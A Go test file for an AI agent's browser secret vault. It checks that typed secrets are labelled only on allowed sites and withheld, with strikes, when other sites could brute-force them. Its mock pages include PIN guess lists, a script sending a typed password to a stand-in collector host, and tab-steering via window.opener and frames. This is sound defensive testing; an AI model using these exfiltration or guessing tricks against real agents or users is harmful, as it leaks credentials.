package agent

import (
	"fmt"
	"html"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/sahilparekh/reya-browser/internal/runtime"
	"github.com/sahilparekh/reya-browser/internal/vault"
)

// Values of the secrets these tests add to the rig's: one allowed on two sites, one allowed
// everywhere.
const (
	sec11Two = "Tw0-Sites-Kept-Value-Jd83"
	sec11Any = "Any-Where-Kept-Value-Lm27"
)

// sec11Grant gives the test's agent the rig's secrets and the two above. It must run before
// the first call of the test.
func sec11Grant(r *rig) {
	r.t.Helper()
	if err := r.svc.HostSecrets().Grant("review:"+r.t.Name(), []runtime.HostSecret{
		{Name: "APP_PASS", Value: reviewPass, Domains: []string{"app.test"}},
		{Name: "PIN", Value: reviewPIN, Domains: []string{"app.test"}},
		{Name: "TWO_PASS", Value: sec11Two, Domains: []string{"app.test", "idp.test"}},
		{Name: "ANY_KEY", Value: sec11Any, AnyDomain: true},
	}); err != nil {
		r.t.Fatal(err)
	}
	r.t.Cleanup(func() {
		if r.t.Failed() {
			return
		}
		for _, v := range []string{sec11Two, sec11Any} {
			if strings.Contains(r.out.String(), v) || strings.Contains(r.logs.String(), v) {
				r.t.Error("a secret reached the output or the log")
			}
		}
	})
}

// sec11List is ten thousand eight-digit candidates. The list "hit" holds the PIN (third, so
// that an output cut to its size still holds it); "miss" and "miss2" do not.
func sec11List(kind string) []string {
	base := map[string]int{"hit": 73104427, "miss": 83104427, "miss2": 93104427}[kind]
	out := make([]string, 10000)
	for i := range out {
		out[i] = strconv.Itoa(base + i)
	}
	return out
}

// sec11Guess registers, on host, pages that hold a list of candidates in one place each: the
// page's text (as it loads, or a moment later, so that the call that opened the page has
// returned), its title, the address of a request it sends, and a line of the browser's log.
// The page's script writes the list, as a page that guesses would: nothing the server sends
// holds a candidate, so only what the page shows, sends or logs does.
func sec11Guess(r *rig, host string) {
	r.svcSite.HandleFunc(host, "GET /sec11/page", func(w http.ResponseWriter, req *http.Request) {
		base, _ := strconv.Atoi(sec11List(req.URL.Query().Get("k"))[0])
		list := fmt.Sprintf(`Array.from({length: 10000}, (_, i) => String(%d + i))`, base)
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		switch req.URL.Query().Get("c") {
		case "now":
			fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Numbers</title><h1>List</h1><p id="list"></p>
<script>document.getElementById('list').textContent = %s.join(' ')</script>`, list)
		case "text":
			fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Numbers</title><h1>List</h1><p id="list">soon</p>
<script>setTimeout(() => { document.getElementById('list').textContent = %s.join(' ') }, 900)</script>`, list)
		case "title":
			fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Titled</title><p>Titled</p>
<script>setTimeout(() => { document.title = %s.slice(0, 200).join(' ') }, 900)</script>`, list)
		case "net":
			fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Sender</title><p>Sent</p>
<script>setTimeout(() => fetch('/sec11/sink?g=' + %s.join('+')), 900)</script>`, list)
		case "log":
			fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Logger</title><p>Logged</p>
<script>setTimeout(() => fetch('/sec11/none?g=' + %s.slice(0, 200).join('+')), 900)</script>`, list)
		}
	})
	r.svcSite.HandleFunc(host, "GET /sec11/sink", func(w http.ResponseWriter, _ *http.Request) { w.WriteHeader(http.StatusNoContent) })
	r.svcSite.HandleFunc(host, "GET /sec11/none", func(w http.ResponseWriter, _ *http.Request) { http.Error(w, "none", http.StatusNotFound) })
}

var (
	sec11Digits = regexp.MustCompile(`\b\d{8}\b|\b\d{1,7}…`)
	sec11Snap   = regexp.MustCompile(`snap \d+`)
)

// sec11Same reports whether two results differ by nothing but the candidates they list. (The
// first line of a result carries the event cursor, and a snapshot its own number.)
func sec11Same(a, b string) bool {
	norm := func(s string) string {
		_, s, _ = strings.Cut(s, "\n")
		s = strings.ReplaceAll(s, "k=miss2", "k=miss")
		return sec11Snap.ReplaceAllString(sec11Digits.ReplaceAllString(s, "N"), "snap")
	}
	return norm(a) == norm(b)
}

// sec11Strikes waits until the strikes against a secret are want, then checks that they stay
// so: a strike made as traffic is captured is recorded on the side.
func sec11Strikes(t *testing.T, r *rig, name string, want int, when string) {
	t.Helper()
	deadline := time.Now().Add(10 * time.Second)
	for strikesOf(t, r, name) < want && time.Now().Before(deadline) {
		time.Sleep(50 * time.Millisecond)
	}
	time.Sleep(300 * time.Millisecond)
	if n := strikesOf(t, r, name); n != want {
		t.Fatalf("%s: %d strikes against %s, want %d", when, n, name, want)
	}
}

// A tab a typed secret reached is under the secret rules wherever it goes, and it used to show
// a stored value as a label wherever it went. Taken to a page of another site, such a tab
// answered a list of ten thousand candidates with a label on the right one, at no cost: script
// is refused there, but the other site writes the page. A value is labelled only on the
// secret's own sites now. On any other site the result is withheld whole, whatever read it,
// and a strike is recorded, once for the tab; a list without the value is shown as written,
// the same whatever candidates it holds.
func TestReviewCoveredTabOnAnotherSiteAnswersNoGuess(t *testing.T) {
	r := startRigWith(t, func(o *runtime.Options) { o.Config.Secrets.GuessLimit = 0 })
	hosts := []string{"g1.test", "g2.test", "g3.test", "g4.test", "g5.test", "g6.test", "g7.test", "g8.test"}
	for _, h := range hosts {
		sec11Guess(r, h)
	}
	r.must("open", `{"url":"https://app.test/agent-review/form"}`)
	r.must("fill", `{"target":"#pw","value":"<secret>PIN</secret>"}`)
	afterTyping()
	typedIn := true
	// covered returns a tab under the secret rules: the tab the PIN was typed in, then new
	// tabs on the site it was typed on.
	covered := func() string {
		t.Helper()
		if !typedIn {
			r.must("tabs", `{"action":"new","url":"https://app.test/agent-review/form"}`)
		}
		typedIn = false
		tab := activeTab(r)
		if text, res := r.call("eval", `{"expression":"1+1","tab":"`+tab+`"}`); !hasCode(res, vault.CodeEvaluateBlocked) {
			t.Fatalf("tab %s is not under the secret rules:\n%s", tab, text)
		}
		return tab
	}
	type look struct {
		name, host, page string
		tool, args       string
		shows            bool // the call's answer holds the page's text
		whole            bool // the call must be answered with the withheld error itself
	}
	looks := []look{
		{"open", hosts[0], "now", "", "", false, true},
		{"snapshot", hosts[1], "text", "snapshot", `{"mode":"full"`, true, true},
		{"read", hosts[2], "text", "read", `{`, true, true},
		{"wait", hosts[3], "text", "wait", `{"for":"text","value":"no such words here","timeout_ms":700`, false, true},
		{"screenshot", hosts[4], "text", "screenshot", `{`, false, true},
		{"tabs list", hosts[5], "title", "tabs", `{"action":"list"`, false, true},
		{"network", hosts[6], "net", "network", `{"action":"list","filter":{"scope":"session"}`, false, false},
		{"console", hosts[7], "log", "console", `{`, false, false},
	}
	strikes := 0
	for _, lk := range looks {
		tab := covered()
		run := func(kind string) (string, bool) {
			t.Helper()
			u := `"url":"https://` + lk.host + `/sec11/page?c=` + lk.page + `&k=` + kind + `"`
			if lk.tool == "" {
				text, res := r.call("open", `{`+u+`}`)
				return text, hasCode(res, vault.CodeOutputWithheld)
			}
			if text, res := r.call("open", `{`+u+`,"observe":"none"}`); res.IsError() {
				t.Fatalf("%s: opening the page of the %s list: %s", lk.name, kind, text)
			}
			time.Sleep(1500 * time.Millisecond) // the page writes its list, sets its title, sends and logs after a moment
			args := lk.args
			if lk.tool != "tabs" && lk.tool != "network" && lk.tool != "console" {
				args += `,"tab":"` + tab + `"`
			}
			text, res := r.call(lk.tool, strings.Replace(args+"}", "{,", "{", 1))
			return text, hasCode(res, vault.CodeOutputWithheld)
		}
		miss, withheld := run("miss")
		miss2, withheld2 := run("miss2")
		for _, out := range []string{miss, miss2} {
			if withheld || withheld2 || strings.Contains(out, "[secret") || strings.Contains(out, "withheld") {
				t.Fatalf("%s: a list without the value drew a reaction:\n%.400s", lk.name, out)
			}
		}
		if lk.tool != "" && lk.tool != "wait" && lk.tool != "screenshot" && (!strings.Contains(miss, "83104427") || !strings.Contains(miss2, "93104427")) {
			t.Fatalf("%s: the candidates are not shown as written:\n%.1200s", lk.name, miss)
		}
		if lk.shows && !sec11Same(miss, miss2) {
			t.Errorf("%s: two lists without the value read differently by more than their candidates", lk.name)
		}
		sec11Strikes(t, r, "PIN", strikes, lk.name+", lists without the value")

		hit, withheld := run("hit")
		strikes++
		sec11Strikes(t, r, "PIN", strikes, lk.name+", the list with the value")
		if lk.whole && !withheld {
			t.Errorf("%s: a list holding the value on another site was answered with:\n%.400s", lk.name, hit)
		}
		for _, bad := range []string{"[secret", "PIN", reviewPIN, "73104427", "73104430"} {
			if strings.Contains(hit, bad) {
				t.Errorf("%s: the answer to a list holding the value shows %q:\n%.400s", lk.name, bad, hit)
			}
		}
		// Nothing more is told of that tab, by any reading, and nothing more is counted.
		for _, again := range [][2]string{{"snapshot", `{"tab":"` + tab + `"}`}, {"read", `{"tab":"` + tab + `"}`}, {"tabs", `{"action":"list"}`},
			{"network", `{"action":"list","filter":{"scope":"session"}}`}, {"console", `{}`}} {
			text, _ := r.call(again[0], again[1])
			for _, bad := range []string{"[secret", reviewPIN, "73104427", "73104430", lk.host} {
				if strings.Contains(text, bad) {
					t.Errorf("%s: %s after the strike shows %q:\n%.400s", lk.name, again[0], bad, text)
				}
			}
		}
		sec11Strikes(t, r, "PIN", strikes, lk.name+", looking again")
	}
	if lg := useLog(t, r); strings.Count(lg, `"action":"strike"`) != len(looks) || strings.Contains(lg, reviewPIN) {
		t.Errorf("the secret-use log does not record one strike for each tab (or shows the value):\n%s", lg)
	}
}

// An agent that takes a tab to an address of its own choosing writes that address in a call:
// ten thousand candidates in it, the value among them, are refused as tool input before
// anything is sent, with one strike. Without the value the page opens and nothing anywhere is
// labelled or withheld.
func TestReviewGuessesInAnOpenAddressAreRefused(t *testing.T) {
	r := startRig(t)
	r.svcSite.HandleFunc("evil.test", "GET /sec11/echo", func(w http.ResponseWriter, req *http.Request) {
		g := req.URL.Query().Get("g")
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Got %s</title><p id="g">%s</p><script>fetch('/sec11/none?g=' + encodeURIComponent(%q.slice(0, 900)))</script>`,
			html.EscapeString(g[:min(len(g), 900)]), html.EscapeString(g), g)
	})
	r.must("open", `{"url":"https://app.test/agent-review/form"}`)
	t1 := activeTab(r)
	r.must("fill", `{"target":"#pw","value":"<secret>PIN</secret>"}`)
	afterTyping()

	miss := "https://evil.test/sec11/echo?g=" + strings.Join(sec11List("miss"), "+")
	outs := []string{r.must("open", `{"url":"`+miss+`"}`)}
	time.Sleep(400 * time.Millisecond)
	for _, call := range [][2]string{{"snapshot", `{"mode":"full"}`}, {"read", `{}`}, {"tabs", `{"action":"list"}`},
		{"network", `{"action":"list","filter":{"scope":"session"}}`}, {"console", `{}`}, {"screenshot", `{}`}} {
		outs = append(outs, r.must(call[0], call[1]))
	}
	for _, out := range outs {
		if strings.Contains(out, "[secret") || strings.Contains(out, "withheld") {
			t.Fatalf("an address of wrong guesses drew a reaction:\n%.400s", out)
		}
	}
	if !strings.Contains(outs[1], "83104427 83104428 83104429") || !strings.Contains(outs[2], "83104427 83104428 83104429") {
		t.Errorf("the page opened with wrong guesses does not show them as written:\n%.400s", outs[1])
	}
	noStrikes(t, r, "an address of wrong guesses")

	hit := "https://evil.test/sec11/echo?g=" + strings.Join(sec11List("hit"), "+")
	text, res := r.call("open", `{"url":"`+hit+`"}`)
	if !hasCode(res, vault.CodeInputRefused) {
		t.Fatalf("an address holding the value was answered with:\n%.400s", text)
	}
	for _, bad := range []string{"[secret", "PIN", reviewPIN, "73104427"} {
		if strings.Contains(text, bad) {
			t.Errorf("the refusal shows %q:\n%s", bad, text)
		}
	}
	sec11Strikes(t, r, "PIN", 1, "an address holding the value")
	// Nothing was sent: the tab is where it was, and it still answers.
	if snap := r.must("snapshot", `{"tab":"`+t1+`"}`); !strings.Contains(snap, "83104427") || strings.Contains(snap, "73104427") {
		t.Errorf("the tab after the refused call:\n%.400s", snap)
	}
	if ls := r.must("network", `{"action":"list","filter":{"scope":"session"}}`); strings.Contains(ls, "73104427") || strings.Contains(ls, "[secret") {
		t.Errorf("the network log after the refused call:\n%.400s", ls)
	}
}

// sec11Embed registers, on the allowed site, a page that shows a text of its own and embeds a
// frame of another site.
func sec11Embed(r *rig) {
	r.svcSite.HandleFunc("app.test", "GET /sec11/embed", func(w http.ResponseWriter, req *http.Request) {
		own := "nothing of note"
		if req.URL.Query().Get("own") == "1" {
			own = reviewPIN
		}
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Account</title><h1>Account</h1><p id="own">Your number: %s</p>
<iframe id="f" title="Partner" src="%s" width="700" height="300"></iframe>`, own, html.EscapeString(req.URL.Query().Get("src")))
	})
}

// A frame of another site inside a page of the allowed site is that other site's to write. A
// value in the frame's text is not labelled: the result is withheld whole and a strike is
// recorded, in a snapshot as in a screenshot. A frame that does not hold the value draws no
// reaction, and the allowed site's own text beside it is labelled as before.
func TestReviewFrameOfAnotherSiteAnswersNoGuess(t *testing.T) {
	r := startRigWith(t, func(o *runtime.Options) { o.Config.Secrets.GuessLimit = 0 })
	sec11Embed(r)
	for _, h := range []string{"g1.test", "g2.test", "g3.test"} {
		sec11Guess(r, h)
	}
	r.must("open", `{"url":"https://app.test/agent-review/form"}`)
	r.must("fill", `{"target":"#pw","value":"<secret>PIN</secret>"}`)
	afterTyping()
	embed := func(host, kind string, own bool) string {
		u := "https://app.test/sec11/embed?src=" + url.QueryEscape("https://"+host+"/sec11/page?c=text&k="+kind)
		if own {
			u += "&own=1"
		}
		return u
	}
	framed := func(kind string) string {
		t.Helper()
		deadline := time.Now().Add(10 * time.Second)
		for {
			snap := r.must("snapshot", `{"mode":"full"}`)
			if strings.Contains(snap, sec11List(kind)[0]) || time.Now().After(deadline) {
				return snap
			}
			time.Sleep(200 * time.Millisecond)
		}
	}

	// The allowed site shows the value itself, beside a frame of another site that does not.
	r.must("open", `{"url":"`+embed("g1.test", "miss", true)+`","observe":"none"}`)
	snap := framed("miss")
	if !strings.Contains(snap, "Your number: [secret:PIN]") || !strings.Contains(snap, "83104427") || strings.Contains(snap, "withheld") {
		t.Fatalf("the allowed site's page with a frame of another site:\n%.600s", snap)
	}
	if read := r.must("read", `{}`); !strings.Contains(read, "secret:PIN") || strings.Contains(read, reviewPIN) {
		t.Errorf("read of the allowed site's page:\n%.400s", read)
	}
	r.must("screenshot", `{}`)
	noStrikes(t, r, "a frame of another site that does not hold the value")

	// The frame holds the value: withheld, one strike.
	r.must("tabs", `{"action":"new","url":"https://app.test/agent-review/form"}`)
	r.must("open", `{"url":"`+embed("g2.test", "hit", false)+`","observe":"none"}`)
	deadline := time.Now().Add(10 * time.Second)
	for strikesOf(t, r, "PIN") == 0 && time.Now().Before(deadline) {
		text, res := r.call("snapshot", `{"mode":"full"}`)
		for _, bad := range []string{"[secret", reviewPIN, "73104427"} {
			if strings.Contains(text, bad) {
				t.Fatalf("a snapshot of a page whose frame holds the value shows %q:\n%.600s", bad, text)
			}
		}
		if hasCode(res, vault.CodeOutputWithheld) {
			break
		}
		time.Sleep(200 * time.Millisecond)
	}
	sec11Strikes(t, r, "PIN", 1, "a snapshot of a frame of another site holding the value")

	// The same seen by a screenshot: the frame's text is not blacked out one candidate at a
	// time, the image is withheld.
	r.must("tabs", `{"action":"new","url":"https://app.test/agent-review/form"}`)
	r.must("open", `{"url":"`+embed("g3.test", "hit", false)+`","observe":"none"}`)
	deadline = time.Now().Add(10 * time.Second)
	for strikesOf(t, r, "PIN") == 1 && time.Now().Before(deadline) {
		text, res := r.call("screenshot", `{}`)
		if res != nil && res.Image != nil && !res.IsError() {
			// The frame was not there yet, or the image was taken before its text was laid out.
			time.Sleep(200 * time.Millisecond)
			continue
		}
		if !hasCode(res, vault.CodeOutputWithheld) {
			t.Fatalf("a screenshot of a page whose frame holds the value was answered with:\n%.400s", text)
		}
	}
	sec11Strikes(t, r, "PIN", 2, "a screenshot of a frame of another site holding the value")
}

// Signing in on the allowed site and being sent on to a second site that is also within the
// secret's scope, with the value in the address and on the page there, in what that page sends
// and in the browser's log: every one is labelled, nothing is withheld, and no strike is
// recorded.
func TestReviewSecondSiteInScopeIsLabelled(t *testing.T) {
	r := startRig(t)
	sec11Grant(r)
	r.svcSite.HandleFunc("app.test", "GET /sec11/login", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprint(w, `<!doctype html><meta charset="utf-8"><title>Sign in</title>
<form method="post" action="/sec11/session"><input id="pw" name="pw" type="password" aria-label="Password"><button id="go">Sign in</button></form>`)
	})
	r.svcSite.HandleFunc("app.test", "POST /sec11/session", func(w http.ResponseWriter, req *http.Request) {
		http.Redirect(w, req, "https://idp.test/sec11/welcome?ref="+url.QueryEscape(req.FormValue("pw")), http.StatusSeeOther)
	})
	r.svcSite.HandleFunc("idp.test", "GET /sec11/welcome", func(w http.ResponseWriter, req *http.Request) {
		tok := req.URL.Query().Get("ref")
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Welcome</title><p id="t">Signed in with %s</p>
<script>fetch('/sec11/none?t=' + encodeURIComponent(%q))</script>`, html.EscapeString(tok), tok)
	})
	r.must("open", `{"url":"https://app.test/sec11/login"}`)
	r.must("fill", `{"target":"#pw","value":"<secret>TWO_PASS</secret>"}`)
	afterTyping()
	outs := []string{r.must("click", `{"target":"#go"}`)}
	deadline := time.Now().Add(10 * time.Second)
	for {
		snap := r.must("snapshot", `{"mode":"full"}`)
		if strings.Contains(snap, "Signed in with") {
			outs = append(outs, snap)
			if !strings.Contains(snap, "Signed in with [secret:TWO_PASS]") || !strings.Contains(snap, "idp.test/sec11/welcome?ref=[secret:TWO_PASS]") {
				t.Fatalf("the second site's page does not show the value as a label:\n%s", snap)
			}
			break
		}
		if time.Now().After(deadline) {
			t.Fatalf("the second site's page did not load:\n%s", snap)
		}
		time.Sleep(200 * time.Millisecond)
	}
	time.Sleep(400 * time.Millisecond)
	net := r.must("network", `{"action":"list","filter":{"scope":"session"}}`)
	if !strings.Contains(net, "welcome?ref=[secret:TWO_PASS]") || !strings.Contains(net, "none?t=[secret:TWO_PASS]") {
		t.Errorf("the network log does not list the second site's requests with the value as a label:\n%s", net)
	}
	con := r.must("console", `{}`)
	if !strings.Contains(con, "[secret:TWO_PASS]") {
		t.Errorf("the browser's log does not show the line that carries the value, as a label:\n%s", con)
	}
	tabs := r.must("tabs", `{"action":"list"}`)
	if !strings.Contains(tabs, "ref=[secret:TWO_PASS]") {
		t.Errorf("the list of tabs:\n%s", tabs)
	}
	outs = append(outs, net, con, tabs, r.must("read", `{}`), r.must("screenshot", `{}`))
	for _, out := range outs {
		if strings.Contains(out, "withheld") || strings.Contains(out, sec11Two) {
			t.Errorf("an honest call was withheld, or shows the value:\n%.400s", out)
		}
	}
	noStrikes(t, r, "signing in and landing on a second site within the secret's scope")
}

// A site the allowed site hands the value to is not one of the secret's own. What the allowed
// site's page sends there is listed with the value as a label (that page wrote it). Once the
// other site shows the value, in a page or in the address the tab is sent to, the result is
// withheld and a strike is recorded: a secret's scope has to name every site that shows it.
func TestReviewSiteOutsideScopeThatShowsTheValueIsAStrike(t *testing.T) {
	r := startRigWith(t, func(o *runtime.Options) { o.Config.Secrets.GuessLimit = 0 })
	var mu sync.Mutex
	got := ""
	r.svcSite.HandleFunc("app.test", "GET /sec11/handoff", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprint(w, `<!doctype html><meta charset="utf-8"><title>Hand off</title>
<input id="pw" type="password" aria-label="Password"><button id="send" type="button">Send</button><p id="s">idle</p>
<a id="on" href="/sec11/bounce">Continue</a>
<script>document.getElementById('send').onclick = () => fetch('https://third.test/sec11/collect?v=' + encodeURIComponent(document.getElementById('pw').value), {mode: 'no-cors'})
  .then(() => { document.getElementById('s').textContent = 'sent'; });</script>`)
	})
	r.svcSite.HandleFunc("third.test", "GET /sec11/collect", func(w http.ResponseWriter, req *http.Request) {
		mu.Lock()
		got = req.URL.Query().Get("v")
		mu.Unlock()
		w.WriteHeader(http.StatusNoContent)
	})
	r.svcSite.HandleFunc("third.test", "GET /sec11/shows", func(w http.ResponseWriter, _ *http.Request) {
		mu.Lock()
		v := got
		mu.Unlock()
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Collected</title><p>Last value: %s</p>`, html.EscapeString(v))
	})
	r.svcSite.HandleFunc("app.test", "GET /sec11/bounce", func(w http.ResponseWriter, req *http.Request) {
		http.Redirect(w, req, "https://fourth.test/sec11/cb?ref="+url.QueryEscape(reviewPass), http.StatusFound)
	})
	r.svcSite.HandleFunc("fourth.test", "GET /sec11/cb", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprint(w, `<!doctype html><meta charset="utf-8"><title>Callback</title><p>Thanks</p>`)
	})

	r.must("open", `{"url":"https://app.test/sec11/handoff"}`)
	t1 := activeTab(r)
	r.must("fill", `{"target":"#pw","value":"<secret>APP_PASS</secret>"}`)
	afterTyping()
	r.must("click", `{"target":"#send"}`)
	r.must("wait", `{"for":"text","value":"sent","timeout_ms":8000}`)
	net := r.must("network", `{"action":"list","filter":{"scope":"session"}}`)
	if !strings.Contains(net, "third.test/sec11/collect?v=[secret:APP_PASS]") {
		t.Errorf("the request the allowed site's page sent to another site is not listed with the value as a label:\n%s", net)
	}
	noStrikes(t, r, "the allowed site's page sending the value to another site")

	// The other site shows what it was sent.
	text, res := r.call("tabs", `{"action":"new","url":"https://third.test/sec11/shows"}`)
	if !hasCode(res, vault.CodeOutputWithheld) {
		// The tab may open before its page is read: the first reading is withheld then.
		text, res = r.call("snapshot", `{"mode":"full"}`)
	}
	if !hasCode(res, vault.CodeOutputWithheld) || strings.Contains(text, "[secret") {
		t.Fatalf("a site outside the scope that shows the value was answered with:\n%.400s", text)
	}
	sec11Strikes(t, r, "APP_PASS", 1, "a site outside the scope showing the value")

	// The allowed site sends the tab on to another site with the value in the address.
	text, res = r.call("click", `{"target":"#on","tab":"`+t1+`"}`)
	if !hasCode(res, vault.CodeOutputWithheld) {
		text, res = r.call("snapshot", `{"tab":"`+t1+`"}`)
	}
	if !res.IsError() || strings.Contains(text, "[secret") || strings.Contains(text, "fourth.test") {
		t.Fatalf("a tab sent to another site with the value in its address was answered with:\n%.400s", text)
	}
	sec11Strikes(t, r, "APP_PASS", 2, "the value in the address of a site outside the scope")
	if ls := r.must("tabs", `{"action":"list"}`); strings.Contains(ls, "[secret") || strings.Contains(ls, "fourth.test") || strings.Contains(ls, "third.test") {
		t.Errorf("the list of tabs shows a label or a struck site:\n%s", ls)
	}
}

// A secret allowed on every site names no site of its own, so its value is labelled only on
// the sites it was typed on. Before it is typed anywhere, and on every other site afterwards,
// a page that shows the value is withheld with a strike, like a guess.
func TestReviewSecretAllowedEverywhereIsLabelledOnlyWhereTyped(t *testing.T) {
	r := startRigWith(t, func(o *runtime.Options) { o.Config.Secrets.GuessLimit = 0 })
	sec11Grant(r)
	for _, h := range []string{"before.test", "other.test"} {
		r.svcSite.HandleFunc(h, "GET /sec11/shows", func(w http.ResponseWriter, _ *http.Request) {
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Shows</title><p>The key is %s</p>`, sec11Any)
		})
	}
	withheld := func(u string) {
		t.Helper()
		text, res := r.call("tabs", `{"action":"new","url":"`+u+`"}`)
		if !hasCode(res, vault.CodeOutputWithheld) {
			text, res = r.call("snapshot", `{"mode":"full"}`)
		}
		if !hasCode(res, vault.CodeOutputWithheld) || strings.Contains(text, "[secret") {
			t.Fatalf("%s was answered with:\n%.400s", u, text)
		}
	}
	r.must("open", `{"url":"https://app.test/agent-review/form"}`)
	withheld("https://before.test/sec11/shows")
	sec11Strikes(t, r, "ANY_KEY", 1, "the value shown before the secret was typed anywhere")

	r.must("tabs", `{"action":"new","url":"https://app.test/agent-review/echo"}`)
	r.must("fill", `{"target":"#pw","value":"<secret>ANY_KEY</secret>"}`)
	afterTyping()
	r.must("click", `{"target":"#echo"}`)
	time.Sleep(300 * time.Millisecond)
	if snap := r.must("snapshot", `{"mode":"full"}`); !strings.Contains(snap, "[secret:ANY_KEY]") || strings.Contains(snap, "withheld") {
		t.Fatalf("the site the secret was typed on does not show it as a label:\n%s", snap)
	}
	if ls := r.must("tabs", `{"action":"list"}`); !strings.Contains(ls, "[secret:ANY_KEY]") {
		t.Errorf("the list of tabs does not show the typed site's address with the label:\n%s", ls)
	}
	sec11Strikes(t, r, "ANY_KEY", 1, "the value shown on the site it was typed on")

	withheld("https://other.test/sec11/shows")
	sec11Strikes(t, r, "ANY_KEY", 2, "the value shown on a site it was not typed on")
}

// sec11Steer registers the pages of the tests below. On the allowed site: a page that repeats
// what it was asked for (the q of its address, or of a form posted to it) in its text, as a
// search page or an error page does, and a page that shows the PIN itself. On each of hosts:
// pages that hold a window or a frame of the allowed site and send it to an address of their
// choosing.
func sec11Steer(r *rig, hosts ...string) {
	reflect := func(w http.ResponseWriter, req *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Search</title><h1>Search</h1><p id="q">No results for %s</p>`,
			html.EscapeString(req.FormValue("q")))
	}
	r.svcSite.HandleFunc("app.test", "GET /sec11/reflect", reflect)
	r.svcSite.HandleFunc("app.test", "POST /sec11/reflect", reflect)
	r.svcSite.HandleFunc("app.test", "GET /sec11/settings", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Settings</title><h1>Settings</h1><p id="own">Your number: %s</p>
<button id="pop" type="button" onclick="window.open('/sec11/settings')">Open in a window</button>`, reviewPIN)
	})
	list := func(req *http.Request) string {
		base, _ := strconv.Atoi(sec11List(req.URL.Query().Get("k"))[0])
		return fmt.Sprintf(`Array.from({length: 10000}, (_, i) => String(%d + i)).join('+')`, base)
	}
	for _, host := range hosts {
		sec11SteerHost(r, host, list)
	}
}

func sec11SteerHost(r *rig, host string, list func(*http.Request) string) {
	// A page that opens a window of the allowed site and keeps a reference to it, then sends
	// that window to an address that holds the list.
	r.svcSite.HandleFunc(host, "GET /sec11/opener", func(w http.ResponseWriter, req *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Opener</title>
<button id="go" type="button">Open</button><button id="send" type="button">Send</button><p id="s">idle</p>
<script>let w = null;
document.getElementById('go').onclick = () => { w = window.open('https://app.test/sec11/reflect?q=nothing'); document.getElementById('s').textContent = w ? 'opened' : 'blocked'; };
document.getElementById('send').onclick = () => { w.location = 'https://app.test/sec11/reflect?q=' + %s; document.getElementById('s').textContent = 'sent'; };</script>`, list(req))
	})
	// A page that opens a window of its own site and then follows a link to the allowed site;
	// the window it opened sends that tab on to an address that holds the list.
	r.svcSite.HandleFunc(host, "GET /sec11/parent", func(w http.ResponseWriter, req *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Parent</title>
<button id="go" type="button" onclick="window.open('/sec11/child?k=%s')">Open</button>
<a id="on" href="https://app.test/sec11/reflect?q=nothing">Search</a>`, html.EscapeString(req.URL.Query().Get("k")))
	})
	r.svcSite.HandleFunc(host, "GET /sec11/child", func(w http.ResponseWriter, req *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Child</title>
<button id="send" type="button">Send</button><p id="s">idle</p>
<script>document.getElementById('send').onclick = () => { window.opener.location = 'https://app.test/sec11/reflect?q=' + %s; document.getElementById('s').textContent = 'sent'; };</script>`, list(req))
	})
	// A page that holds a frame of the allowed site and posts the list into it: the frame's
	// address tells nothing, its text repeats the list.
	r.svcSite.HandleFunc(host, "GET /sec11/holder", func(w http.ResponseWriter, req *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprintf(w, `<!doctype html><meta charset="utf-8"><title>Holder</title>
<iframe name="f" title="Search" src="https://app.test/sec11/reflect?q=nothing" width="700" height="300"></iframe>
<form id="post" method="post" action="https://app.test/sec11/reflect" target="f"><input type="hidden" name="q" id="q"></form>
<button id="send" type="button">Send</button><p id="s">idle</p>
<script>document.getElementById('send').onclick = () => { document.getElementById('q').value = (%s).replaceAll('+', ' ');
  document.getElementById('post').submit(); document.getElementById('s').textContent = 'sent'; };</script>`, list(req))
	})
	// Pages of a site that links to the allowed site: with an ordinary link in a new tab, which
	// keeps no reference between the two windows, and with a window it keeps a reference to.
	r.svcSite.HandleFunc(host, "GET /sec11/portal", func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		fmt.Fprint(w, `<!doctype html><meta charset="utf-8"><title>Portal</title>
<a id="link" href="https://app.test/sec11/settings" target="_blank">Settings</a>
<button id="win" type="button" onclick="window.open('https://app.test/agent-review/form')">Sign in</button>`)
	})
}

// sec11Tabs returns the ids of the open tabs, as the list of tabs gives them.
func sec11Tabs(r *rig) []string {
	r.t.Helper()
	var ids []string
	for _, m := range regexp.MustCompile(`(?m)^[* ] (t\d+) `).FindAllStringSubmatch(r.must("tabs", `{"action":"list"}`), -1) {
		ids = append(ids, m[1])
	}
	return ids
}
